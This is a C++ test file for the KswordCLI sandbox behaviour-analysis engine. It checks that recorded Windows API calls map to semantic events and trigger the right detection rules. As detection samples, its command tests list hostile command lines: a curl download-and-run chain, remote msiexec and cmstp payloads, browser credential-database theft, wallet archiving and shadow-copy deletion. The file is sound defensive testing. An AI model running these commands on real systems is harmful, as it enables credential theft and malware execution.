// 语义事件换算（KswordCLI/BehaviorAnalysis/Rules/SandboxSemanticEvents.h）的离线测试。
//
// 规则库里大部分行为规则按 process.start、registry.set、file.created 等类型声明；
// API 记录只发布 api.call，换算错了就会出现两类问题：
//   * 该命中的规则永远不命中（启动 PowerShell、写 Run 键、落地 EXE、远程线程都报不出来）；
//   * 不该命中的规则误报（失败的调用、进程对自己的操作、KSword 监控自身写的文件）。
// 因此这里直接用随程序发布的正式规则文件求值，期望命中的规则 ID 写死，正反用例成对出现。

#include "TestSupport.h"
#include "OfficialRules.h"

#include "../KswordCLI/BehaviorAnalysis/Rules/SandboxSemanticEvents.h"

#include <cstring>
#include <set>
#include <string>
#include <vector>

namespace
{
using namespace Ksword::BehaviorAnalysis::Rules;

// Call：一条 API 调用的已采字段；文本由本对象持有，求值期间保持有效。
struct Call
{
    std::vector<std::pair<std::string, std::string>> text;     // 文本字段。
    std::vector<std::pair<std::string, std::uint64_t>> number; // 数值字段。
    bool succeeded = true;                                     // 调用是否成功。

    // event：按生产投影器的写法生成 api.call 事件。
    SandboxEventProjection event() const
    {
        std::vector<FieldSample> fields; // 与 ProjectApiPresetFields 输出同形。
        fields.push_back({"sandbox.eligible", Quality::Known, true});
        fields.push_back({"result.succeeded", Quality::Known, succeeded});
        for (const auto& [id, value] : text)
        {
            fields.push_back({id, Quality::Known, std::string_view(value)});
        }
        for (const auto& [id, value] : number)
        {
            fields.push_back({id, Quality::Known, value});
        }
        return ProjectSandboxApiEvent(fields);
    }
};

// Match：对一条调用换算出的全部语义事件求值，返回命中的规则 ID。
std::set<std::string> Match(const std::vector<SandboxBehaviorRulePtr>& rules, const Call& call)
{
    std::set<std::string> ids; // 命中的规则。
    const auto original = call.event(); // 原 api.call 事件。
    for (const auto& semantic : DeriveSandboxSemanticEvents(original.View()))
    {
        StreamSandboxBehaviorRules(rules, semantic.View(), [&](SandboxRuleMatch&& match)
        {
            if (match.truth == Truth::True)
            {
                ids.insert(match.rule->identity().id);
            }
        });
    }
    return ids;
}

// TypeOf：换算出的事件类型；没有换算出事件时为空串。
std::string TypeOf(const Call& call)
{
    const auto original = call.event();
    const auto events = DeriveSandboxSemanticEvents(original.View());
    return events.empty() ? std::string() : events.front().eventType.value;
}

// ProcessCall：成功的 CreateProcessW。
Call ProcessCall(const std::string& application, const std::string& commandLine)
{
    return {{{"api.family", "process-start"}, {"api.name", "CreateProcessW"}, {"actor.imagePath", "C:\\Users\\u\\Desktop\\a.exe"},
                {"process.application", application}, {"process.commandLine", commandLine}},
        {{"actor.pid", 100}, {"target.pid", 200}}};
}

// FileCall：CreateFileW，带访问权限与创建方式。
Call FileCall(const std::string& path, std::uint64_t access, std::uint64_t disposition)
{
    return {{{"api.family", "file-open"}, {"api.name", "CreateFileW"}, {"actor.imagePath", "C:\\Users\\u\\Desktop\\a.exe"},
                {"file.path", path}},
        {{"actor.pid", 100}, {"file.desiredAccess", access}, {"file.creationDisposition", disposition}}};
}

// RemoteThread：在 targetPid 里建线程。
Call RemoteThread(std::uint64_t targetPid, std::uint64_t targetCreation)
{
    return {{{"api.family", "thread-create"}, {"api.name", "CreateRemoteThread"}, {"actor.imagePath", "C:\\Users\\u\\Desktop\\a.exe"}},
        {{"actor.pid", 100}, {"actor.creationFileTime", 5000}, {"target.pid", targetPid}, {"target.creationFileTime", targetCreation}}};
}

// TestCreatedImage：映像只在有唯一解释时才确定。
void TestCreatedImage(KswordTests::Suite& suite)
{
    const auto quoted = ResolveCreatedImage("", "\"C:\\Program Files\\App\\run.exe\" /a b"); // 带引号的完整路径。
    suite.expect(quoted.path == "C:\\Program Files\\App\\run.exe" && quoted.name == "run.exe", L"引号内全文是映像路径");
    const auto bare = ResolveCreatedImage("", "powershell -enc AAAA"); // 只有文件名、没有扩展名。
    suite.expect(bare.name == "powershell.exe" && bare.path.empty(), L"只有文件名时补 .exe 且不编造目录");
    const auto ambiguous = ResolveCreatedImage("", "C:\\Program Files\\App\\run.exe /a"); // 未加引号且路径含空格。
    suite.expect(ambiguous.name.empty() && ambiguous.path.empty(), L"有多种解释的命令行不猜映像");
    const auto plain = ResolveCreatedImage("", "  C:\\Windows\\System32\\cmd.exe /c dir"); // 未加引号但首词完整。
    suite.expect(plain.path == "C:\\Windows\\System32\\cmd.exe" && plain.name == "cmd.exe", L"首词是完整文件名时采用");
    const auto application = ResolveCreatedImage("C:\\a\\b.exe", "x y z"); // 显式映像参数优先。
    suite.expect(application.path == "C:\\a\\b.exe", L"映像参数优先于命令行");
    suite.expect(ResolveCreatedImage("", "").name.empty(), L"两者都空时没有映像");
}

// TestProcessStart：进程启动类规则。
void TestProcessStart(KswordTests::Suite& suite, const std::vector<SandboxBehaviorRulePtr>& rules)
{
    const auto encoded = Match(rules, ProcessCall("", "powershell.exe -NoP -EncodedCommand SQBFAFgA")); // 编码命令。
    suite.expect(encoded.contains("powershell-encoded-command-execution"), L"PowerShell 编码命令要命中");
    suite.expect(encoded.contains("script-interpreter"), L"脚本解释器要命中");
    const auto task = Match(rules, ProcessCall("", "schtasks.exe /create /tn a /tr b.exe /sc onlogon")); // 新建计划任务。
    suite.expect(task.contains("scheduled-task-persistence"), L"新建计划任务要命中");
    const auto shadow = Match(rules, ProcessCall("", "vssadmin delete shadows /all /quiet")); // 删除卷影副本。
    suite.expect(shadow.contains("ransomware-shadow-copy-deletion-command"), L"删除卷影副本要命中");
    const auto notepad = Match(rules, ProcessCall("C:\\Windows\\System32\\notepad.exe", "notepad.exe a.txt")); // 普通程序。
    suite.expect(!notepad.contains("script-interpreter") && !notepad.contains("scheduled-task-persistence"), L"启动记事本不命中脚本与任务规则");

    auto failed = ProcessCall("", "powershell.exe -EncodedCommand SQBFAFgA"); // 同样的请求，但系统拒绝了。
    failed.succeeded = false;
    suite.expect(TypeOf(failed).empty(), L"失败的创建请求没有启动进程");

    const auto source = ProcessCall("C:\\a\\b.exe", "b.exe /x").event(); // 父子身份。
    const auto event = DeriveSandboxSemanticEvents(source.View()).front();
    suite.expect(event.data.at("processId").value == "200" && event.data.at("parentProcessId").value == "100", L"主体是新进程，父进程是调用方");
    suite.expect(event.processName.value == "b.exe" && event.processNamesComplete, L"进程名取新进程映像");
    suite.expect(event.data.at("parentProcessName").value == "a.exe", L"父进程名取调用方映像");
}

// TestRegistry：注册表写入类规则。
void TestRegistry(KswordTests::Suite& suite, const std::vector<SandboxBehaviorRulePtr>& rules)
{
    Call run{{{"api.family", "registry-write"}, {"api.name", "RegSetKeyValueW"}, {"actor.imagePath", "C:\\x\\a.exe"},
                 {"registry.path", "hkcu\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"}, {"registry.valueName", "Updater"}},
        {{"actor.pid", 100}}}; // 写自启动项。
    suite.expect(Match(rules, run).contains("registry-run-key-persistence"), L"写 Run 键要命中");
    run.succeeded = false;
    suite.expect(TypeOf(run).empty(), L"写入失败不算持久化");

    Call handleOnly{{{"api.family", "registry-write"}, {"api.name", "RegSetValueExW"}, {"registry.valueName", "Updater"}}, {}}; // 只有句柄。
    const auto event = DeriveSandboxSemanticEvents(handleOnly.event().View()); // 仍然换算，但路径未知。
    suite.expect(event.size() == 1 && event.front().path.quality == Quality::NotCollected, L"没有键路径时保持未采集");
    suite.expect(!Match(rules, handleOnly).contains("registry-run-key-persistence"), L"键路径未知时不判自启动");
}

// TestRegistryKeys：新建键、删除键值与写入数据的完整性。
void TestRegistryKeys(KswordTests::Suite& suite)
{
    Call create{{{"api.family", "registry-create"}, {"api.name", "RegCreateKeyExW"}, {"registry.path", "hklm\\SOFTWARE\\A"}}, {{"registry.disposition", 1}}}; // 新建。
    suite.expect(TypeOf(create) == "registry.create", L"确实新建了键");
    create.number.front().second = 2;
    suite.expect(TypeOf(create).empty(), L"打开已有键不算新建");
    const Call remove{{{"api.family", "registry-delete"}, {"api.name", "RegDeleteValueW"}, {"registry.path", "hkcu\\Software\\A"}, {"registry.valueName", "V"}}, {}}; // 删除值。
    suite.expect(TypeOf(remove) == "registry.delete", L"删除键值");

    Call write{{{"api.family", "registry-write"}, {"api.name", "RegSetValueExW"}, {"registry.path", "hkcu\\Software\\A"}, {"registry.valueName", "V"},
                   {"registry.valueData", "powershell"}}, {{"registry.valueDataCut", 1}}}; // 数据只保存了前一部分。
    const auto source = write.event();
    suite.expect(DeriveSandboxSemanticEvents(source.View()).front().data.at("valueData").quality == Quality::Truncated, L"不完整的数据标成截断");
}

// TestConnections：套接字连接与按网址下载。
void TestConnections(KswordTests::Suite& suite, const std::vector<SandboxBehaviorRulePtr>& rules)
{
    Call connect{{{"api.family", "network-connect"}, {"api.name", "connect"}, {"network.remoteAddress", "203.0.113.5"}}, {{"network.remotePort", 9050}, {"network.socketType", 1}, {"result.status", 10035}}}; // 非阻塞连接。
    connect.succeeded = false;
    suite.expect(TypeOf(connect) == "network.tcp", L"非阻塞连接也表示已经发起");
    suite.expect(Match(rules, connect).contains("tor-or-proxy-port-observed"), L"Tor 端口要命中");
    connect.number.back().second = 10061; // 对端拒绝：控制端已经关闭时最常见。
    suite.expect(TypeOf(connect) == "network.tcp", L"被对端拒绝的连接已经发了出去");
    connect.number.back().second = 10022; // 参数错误，系统没有发出任何数据。
    suite.expect(TypeOf(connect).empty(), L"本机直接拒绝的连接不换算");
    const Call datagram{{{"api.family", "network-connect"}, {"api.name", "connect"}, {"network.remoteAddress", "203.0.113.5"}}, {{"network.remotePort", 9050}, {"network.socketType", 2}}}; // 数据报套接字。
    suite.expect(TypeOf(datagram).empty(), L"数据报套接字的 connect 不联网");
    const Call download{{{"api.family", "network-download"}, {"api.name", "URLDownloadToFileW"}, {"network.url", "http://a.test/gate"}, {"file.path", "C:\\t\\a.exe"}}, {}}; // 按网址下载。
    const auto downloadHits = Match(rules, download); // 命中的规则。
    suite.expect(downloadHits.contains("http-post-or-checkin-beacon"), L"下载地址参与网址规则");
    suite.expect(!downloadHits.contains("http-direct-ip-or-nonstandard-port"), L"普通域名不算直接访问 IP");
    const Call local{{{"api.family", "network-download"}, {"api.name", "URLDownloadToFileW"}, {"network.url", "file:///C:/a.exe"}, {"file.path", "C:\\t\\a.exe"}}, {}}; // 复制本地文件。
    suite.expect(TypeOf(local).empty(), L"file:// 地址不是 HTTP 请求");
}

// TestFiles：落地文件类规则。
void TestFiles(KswordTests::Suite& suite, const std::vector<SandboxBehaviorRulePtr>& rules)
{
    constexpr std::uint64_t kGenericWrite = 0x40000000, kGenericRead = 0x80000000; // 访问权限。
    const std::string startup = "C:\\Users\\u\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\a.lnk"; // 启动文件夹。
    const auto dropped = Match(rules, FileCall("C:\\Users\\u\\AppData\\Local\\Temp\\p.exe", kGenericWrite, 2)); // 覆盖新建 EXE。
    suite.expect(dropped.contains("executable-file-write"), L"落地 EXE 要命中");
    suite.expect(Match(rules, FileCall(startup, kGenericWrite, 1)).contains("persistence-startup-folder-lnk-or-script"), L"写启动文件夹要命中");
    suite.expect(TypeOf(FileCall("C:\\a.exe", kGenericRead, 3)).empty(), L"读取已有文件不是落地");
    const auto renameCall = [](const std::string& from, const std::string& to) // 成功的改名。
    {
        return Call{{{"api.family", "file-rename"}, {"api.name", "MoveFileExW"}, {"file.sourcePath", from}, {"file.path", to}}, {{"actor.pid", 100}}};
    };
    auto deferred = renameCall("C:\\Temp\\p.tmp", "C:\\Temp\\p.exe"); // 重启后才执行。
    deferred.number.push_back({"file.moveFlags", 4});
    suite.expect(TypeOf(deferred).empty(), L"重启后才执行的改名还没有发生");
    const auto armed = renameCall("C:\\Users\\u\\AppData\\Local\\Temp\\p.tmp", "C:\\Users\\u\\AppData\\Local\\Temp\\p.EXE"); // 先写 .tmp 再改成 .exe。
    suite.expect(TypeOf(armed) == "file.renamed", L"改名换算成 file.renamed");
    suite.expect(Match(rules, armed).contains("executable-file-write"), L"改名成 EXE 等同落地 EXE");
    suite.expect(!Match(rules, renameCall("C:\\old\\a.exe", "C:\\new\\a.exe")).contains("executable-file-write"), L"扩展名没变的改名不算新落地文件");
    suite.expect(TypeOf(FileCall("C:\\a.exe", kGenericWrite, 3)).empty(), L"只以写权限打开已有文件，不算已经改动");
    suite.expect(TypeOf(FileCall("C:\\a.txt", kGenericWrite, 5)) == "file.modified", L"截断已有文件是改动");
    suite.expect(TypeOf(FileCall("C:\\a.exe", kGenericWrite, 4)).empty(), L"按需新建的打开方式分不出有没有改动，等写入记录");
    suite.expect(TypeOf(FileCall("\\\\.\\PhysicalDrive0", kGenericWrite, 2)).empty(), L"设备路径不是落地文件");
    suite.expect(TypeOf(FileCall("C:\\t\\KswordApiMon\\config_1.ini", kGenericWrite, 2)).empty(), L"监控自身的文件不换算");

    Call write{{{"api.family", "file-write"}, {"api.name", "WriteFile"}, {"file.path", "C:\\t\\a.ps1"}}, {{"file.transferredBytes", 10}}}; // 写入内容。
    suite.expect(TypeOf(write) == "file.modified", L"写入内容是改动");
    write.number.front().second = 0;
    suite.expect(TypeOf(write).empty(), L"写入零字节没有改动");
}

// TestNetwork：域名解析与 HTTP 请求。
void TestNetwork(KswordTests::Suite& suite, const std::vector<SandboxBehaviorRulePtr>& rules)
{
    const Call open{{{"api.family", "network-request"}, {"api.name", "WinHttpOpenRequest"}, {"actor.imagePath", "C:\\x\\a.exe"},
        {"network.method", "POST"}, {"network.object", "/gate.php?id=1"}}, {}}; // 只打开了请求句柄。
    suite.expect(TypeOf(open).empty(), L"打开请求句柄还没有联网");
    Call send{{{"api.family", "network-request"}, {"api.name", "WinHttpSendRequest"}, {"actor.imagePath", "C:\\x\\a.exe"},
        {"network.method", "POST"}, {"network.url", "https://a.test:8443/gate.php?id=1"}}, {}}; // 典型回连路径。
    suite.expect(TypeOf(send) == "http.request", L"发送请求换算成 http.request");
    const auto hits = Match(rules, send); // 命中的规则。
    suite.expect(hits.contains("http-post-or-checkin-beacon") && hits.contains("http-direct-ip-or-nonstandard-port"), L"回连路径与非常用端口要命中");
    const auto sent = send.event(); // 事件字段。
    const auto request = DeriveSandboxSemanticEvents(sent.View()).front();
    suite.expect(request.data.at("host").value == "a.test" && request.data.at("uri").value == "/gate.php?id=1" && request.data.at("url").value == "a.test:8443/gate.php?id=1",
        L"主机、路径与不带协议的网址");
    send.succeeded = false;
    send.number = {{"result.status", 997}}; // 异步发送。
    suite.expect(TypeOf(send) == "http.request", L"异步发送也算已发出");
    send.number = {{"result.status", 12029}}; // 连不上服务器。
    suite.expect(TypeOf(send).empty(), L"没有发出去的请求不换算");

    Call query{{{"api.family", "network-name-query"}, {"api.name", "GetAddrInfoW"}, {"network.domainLower", "abcdef.example.com"}}, {}}; // 域名解析。
    query.succeeded = false;
    const auto source = query.event();
    const auto events = DeriveSandboxSemanticEvents(source.View());
    suite.expect(events.size() == 1 && events.front().eventType.value == "dns.query", L"解析失败也发出过查询");
    suite.expect(!events.empty() && events.front().data.at("maxLabelLength").value == "7"
        && events.front().data.at("queryLength").value == "18", L"查询长度与最长标签长度");
}

// TestCommands：常见攻击命令要命中对应规则，日常命令不能给出中级以上的结论。
void TestCommands(KswordTests::Suite& suite, const std::vector<SandboxBehaviorRulePtr>& rules)
{
    // 1) 攻击命令与应当命中的规则。这些规则都靠正则判断。
    constexpr std::pair<const char*, const char*> attacks[] = {
        {"curl https://a.test/a.exe -o C:\\Users\\Public\\a.exe && start C:\\Users\\Public\\a.exe", "download-execute-curl-wget-shell-chain"},
        {"cmd.exe /c copy a.exe \\\\host1\\ADMIN$\\a.exe", "lateral-admin-share-binary-copy-command"},
        {"cmd.exe /c copy \"C:\\Users\\bob\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data\" C:\\Users\\Public\\l.db", "credential-browser-database-copy-command"},
        {"tar -cf C:\\Users\\Public\\b.tar C:\\Users\\bob\\Documents\\wallet", "credential-file-archive-staging-command"},
        {"msiexec /i https://a.test/p.msi /quiet", "download-execute-msiexec-remote-package"},
        {"cmstp.exe /s /ns https://a.test/a.inf", "lolbin-cmstp-remote-inf-proxy-execution"},
        {"odbcconf /a {REGSVR C:\\Users\\Public\\a.dll}", "odbcconf-regsvr-user-writable-dll-proxy-execution"},
        {"cmd.exe /c tar -cf C:\\Users\\Public\\b.tar C:\\Users\\\xE5\xBC\xA0\xE4\xB8\x89\\Documents\\wallet", "credential-file-archive-staging-command"}}; // 最后一条带中文用户名。
    for (const auto& [command, rule] : attacks)
    {
        suite.expect(Match(rules, ProcessCall("", command)).contains(rule), L"攻击命令要命中对应规则");
    }
    // 2) 日常命令：打开网址、用户目录里的程序、静默参数、系统查询。
    constexpr const char* ordinary[] = {"curl https://a.test/", "git clone https://github.com/a/b.git", "git status", "explorer.exe", "msiexec /i setup.msi", "regsvr32 /s a.dll",
        "shutdown /s /t 0", "xcopy /s /e a b", "notepad.exe C:\\Users\\bob\\Desktop\\notes.txt", "schtasks.exe /query /fo LIST", "cmd.exe /c \"npm run build\"",
        "\"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe\" --type=utility --lang=zh-CN --url=https://www.a.com",
        "\"C:\\Users\\bob\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe\" --type=renderer --user-data-dir=\"C:\\Users\\bob\\AppData\\Roaming\\Code\"",
        "svchost.exe -k netsvcs -p -s Schedule", "tasklist /svc", "ipconfig /all", "net use", "net user", "whoami", "sc query", "wmic cpu get name", "certutil -hashfile a.iso SHA256"};
    const auto severity = KswordTests::ReadOfficialSeverity(); // 产品级别。
    for (const auto* command : ordinary)
    {
        std::wstring loud; // 级别过高的规则。
        for (const auto& id : Match(rules, ProcessCall("", command)))
        {
            const auto& level = severity.at(id); // 这条规则的级别。
            if (level != "info" && level != "low")
            {
                loud += L' ' + std::wstring(id.begin(), id.end());
            }
        }
        suite.expect(loud.empty(), (L"日常命令级别过高：" + std::wstring(command, command + std::strlen(command)) + loud).c_str());
    }
}

// TestInjection：跨进程操作必须由两侧实例身份确认。
void TestInjection(KswordTests::Suite& suite, const std::vector<SandboxBehaviorRulePtr>& rules)
{
    suite.expect(Match(rules, RemoteThread(200, 6000)).contains("remote-thread-injection-observed"), L"在其它进程建线程要命中");
    suite.expect(TypeOf(RemoteThread(100, 5000)).empty(), L"在自身进程建线程不是注入");
    suite.expect(TypeOf(RemoteThread(100, 6000)).empty(), L"PID 相同而创建时间不同，身份矛盾时不下结论");
    Call unknown{{{"api.family", "thread-create"}, {"api.name", "CreateRemoteThread"}}, {{"actor.pid", 100}, {"target.pid", 200}}}; // 缺创建时间。
    suite.expect(TypeOf(unknown).empty(), L"缺少创建时间时不下结论");
}
}

int RunSandboxSemanticEventsTests()
{
    KswordTests::Suite suite(L"BA semantic events"); // 套件名与 scripts/ksword-expected-suites.json 一致。
    const auto rules = KswordTests::ReadOfficialRules(); // 随程序发布的规则。
    suite.expect(rules.size() > 500, L"正式规则文件读取成功");
    TestCreatedImage(suite);
    TestProcessStart(suite, rules);
    TestRegistry(suite, rules);
    TestRegistryKeys(suite);
    TestConnections(suite, rules);
    TestFiles(suite, rules);
    TestNetwork(suite, rules);
    TestCommands(suite, rules);
    TestInjection(suite, rules);
    suite.report();
    return suite.failures();
}
